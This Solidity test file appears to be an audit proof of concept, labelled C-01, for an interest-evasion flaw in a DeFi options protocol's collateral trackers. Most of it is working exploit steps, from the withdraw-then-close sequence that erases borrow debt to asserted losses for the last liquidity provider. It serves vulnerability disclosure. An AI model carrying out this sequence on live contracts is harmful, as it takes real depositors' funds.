// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.24;
import "./BaseC.sol";

/// C-01: a borrower (option seller) who keeps no shares in the borrowed token's CollateralTracker
/// (collateral entirely in the other tracker, cross-margin) never pays borrow interest:
/// _accrueInterest "penalty" branch burns min(balance)=0 and closing the position zeroes netBorrows,
/// which erases the debt. The accrued interest stays in unrealizedGlobalInterest (totalAssets) forever.
contract C01_InterestEvasion is BaseC {
    function setUp() public {
        _deploy();
    }

    function _run(bool evade) internal returns (uint256 paid, uint256 stuckInterest, uint256 plpShort) {
        _fund(plp, 100e18);
        _fund(alice, 1000e18);
        // short put-side leg on token0 (tokenType 0), far OTM so nothing but interest matters
        TokenId t = _leg(_base(), 0, 0, 0, 5000, 10);
        _mint(alice, _list1(t), t, 50e18, 0);

        if (evade) {
            // same block: pull all token0 collateral out; token1 collateral keeps the account solvent
            uint256 mx = ct0.convertToAssets(ct0.balanceOf(alice));
            vm.prank(alice);
            ct0.withdraw(mx - 1, alice, alice, _list1(t), false);
        }
        uint256 t0Before = token0.balanceOf(alice) + ct0.convertToAssets(ct0.balanceOf(alice));

        vm.warp(block.timestamp + 180 days);
        vm.roll(block.number + 1000);

        uint256 owed = ct0.owedInterest(alice);
        emit log_named_uint("interest owed by alice before close (token0 wei)", owed);
        assertGt(owed, 1e15);

        _burn(alice, new TokenId[](0), t);
        // debt is gone
        assertLt(ct0.owedInterest(alice), 10); // only wei dust of netBorrows remains
        vm.prank(alice);
        ct0.accrueInterest();

        // alice exits whatever she has left in ct0
        uint256 mr = ct0.maxRedeem(alice);
        if (mr > 0) {
            vm.prank(alice);
            ct0.redeem(mr, alice, alice);
        }
        uint256 t0After = token0.balanceOf(alice) + ct0.convertToAssets(ct0.balanceOf(alice));
        paid = t0Before > t0After ? t0Before - t0After : 0;

        (, , , uint256 unreal) = _ms();
        stuckInterest = unreal;

        // last LP: share value vs what can actually be withdrawn
        uint256 plpValue = ct0.convertToAssets(ct0.balanceOf(plp));
        uint256 plpMax = ct0.maxWithdraw(plp);
        plpShort = plpValue - plpMax;
        emit log_named_uint("alice net token0 paid over 180d", paid);
        emit log_named_uint("unrealizedGlobalInterest left with no borrower", stuckInterest);
        emit log_named_uint("PLP share value", plpValue);
        emit log_named_uint("PLP max withdraw", plpMax);
    }

    function _ms() internal view returns (uint256 a, uint256 b, uint256 c, uint256 unreal) {
        (bool ok, bytes memory r) = address(ct0).staticcall(abi.encodeWithSignature("totalAssets()"));
        require(ok);
        uint256 ta = abi.decode(r, (uint256));
        // unrealized = totalAssets - deposited - inAMM ; with no positions inAMM is dust
        (uint256 dep, uint256 inAmm, , ) = _pd();
        unreal = ta - dep - inAmm;
        a = dep; b = inAmm; c = ta;
    }

    function _pd() internal view returns (uint256 dep, uint256 inAmm, uint256 x, uint256 y) {
        (dep, inAmm, x, y) = ct0.getPoolData();
    }

    function test_C01_control_borrowerPaysInterest() public {
        (uint256 paid, uint256 stuck, uint256 plpShort) = _run(false);
        assertGt(paid, 1e15, "control: borrower pays interest");
        assertLt(stuck, 1e6, "control: nothing left unrealized");
        assertLt(plpShort, 1e6);
    }

    function test_C01_zeroBalanceBorrowerPaysNoInterest() public {
        (uint256 paid, uint256 stuck, uint256 plpShort) = _run(true);
        assertLt(paid, 10, "evader pays ~0 interest");
        assertGt(stuck, 1e15, "accrued interest left as phantom asset");
        assertGt(plpShort, 1e15, "LP cannot withdraw the interest he was credited");
        // harm in numbers: the interest alice owed (measured in _run before close, logged) minus what she paid is
        // left as an unbacked asset, and the PLP is short exactly that amount
        assertEq(stuck + paid, 807135998928956750, "unpaid interest == owed (807135998928956750) - paid");
        assertEq(plpShort, stuck, "PLP shortfall == the interest the borrower never paid");
        emit log_named_uint("PLP loss per 1e18 of the PLP's 100e18 deposit", plpShort * 1e18 / 100e18);
    }

    /// chain end: the unpaid interest stays in totalAssets, so the first LP to leave is paid the phantom
    /// interest out of real deposits and the last LP gets back less than he put in.
    function test_C01_chain_lastLpLosesPrincipal() public {
        _fund(plp, 50e18);
        _fund(bob, 50e18); // second LP, same size
        _fund(alice, 1000e18);
        TokenId t = _leg(_base(), 0, 0, 0, 5000, 10);
        _mint(alice, _list1(t), t, 50e18, 0);
        uint256 mx = ct0.convertToAssets(ct0.balanceOf(alice));
        vm.prank(alice);
        ct0.withdraw(mx - 1, alice, alice, _list1(t), false);

        vm.warp(block.timestamp + 180 days);
        _burn(alice, new TokenId[](0), t);

        // LP 1 leaves first at the inflated share price
        uint256 before1 = token0.balanceOf(plp);
        vm.startPrank(plp);
        ct0.redeem(ct0.maxRedeem(plp), plp, plp);
        vm.stopPrank();
        uint256 got1 = token0.balanceOf(plp) - before1;

        // LP 2 is last in line
        uint256 before2 = token0.balanceOf(bob);
        vm.startPrank(bob);
        ct0.redeem(ct0.maxRedeem(bob), bob, bob);
        vm.stopPrank();
        uint256 got2 = token0.balanceOf(bob) - before2;

        emit log_named_uint("LP1 deposited 50e18, got", got1);
        emit log_named_uint("LP2 deposited 50e18, got", got2);
        emit log_named_uint("LP2 shares left (unredeemable)", ct0.balanceOf(bob));
        assertGt(got1, 50e18 + 1e17, "first LP is paid interest nobody paid");
        assertLt(got2, 50e18 - 1e17, "last LP loses principal");
        emit log_named_uint("LP2 principal loss (token0 wei)", 50e18 - got2);
        assertEq(50e18 - got2, 401294523327055972, "last LP loses 0.4013 token0 of a 50 token0 deposit (0.80%)");
    }
}
